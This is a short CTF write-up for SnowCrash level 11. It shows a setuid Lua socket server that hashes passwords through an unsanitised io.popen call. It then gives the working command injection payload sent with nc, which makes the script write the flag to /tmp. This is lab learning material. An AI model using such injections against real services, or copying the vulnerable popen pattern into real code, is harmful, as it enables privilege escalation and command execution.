This time we are giver a `.lua` file, belonging to `flag11` with the setuid bit set.5

```lua
#!/usr/bin/env lua
local socket = require("socket")
local server = assert(socket.bind("127.0.0.1", 5151))

function hash(pass)
  prog = io.popen("echo "..pass.." | sha1sum", "r")
  data = prog:read("*all")
  prog:close()

  data = string.sub(data, 1, 40)

  return data
end


while 1 do
  local client = server:accept()
  client:send("Password: ")
  client:settimeout(60)
  local l, err = client:receive()
  if not err then
      print("trying " .. l)
      local h = hash(l)

      if h ~= "f05d1d066fb246efe0c6f7d095f909a7a0cf34a0" then
          client:send("Erf nope..\n");
      else
          client:send("Gz you dumb*\n")
      end

  end

  client:close()
end
```

Reading it, we can see that it seems to hash the input, then compares it to `f05d1d066fb246efe0c6f7d095f909a7a0cf34a0`. Looking up the hash method being sha1, we go check it using [CrackStation](https://crackstation.net/) and see that it is the hash of `NotSoEasy`. But, as expected, it is not the flag we are seeking.

However, looking at the script, the `popen` line seems suspicious as it contains commands and seems not having any banalization, so we can try inject `; getflag > /tmp/test ; chmod 777 /tmp/test ; echo a` as the password, creating a file in `/tmp` containing our flag.

```bash
level11@SnowCrash:~$ nc localhost 5151
Password: ; getflag > /tmp/test ; chmod 777 /tmp/test ; echo a
Erf nope..
level11@SnowCrash:~$ cat /tmp/test
Check flag.Here is your token : xxxxxxxxxxxxxxxxx
```

And...it absolutely works (tbh by chance it also was the only suspicious line in the script, we're not experimented in Lua)
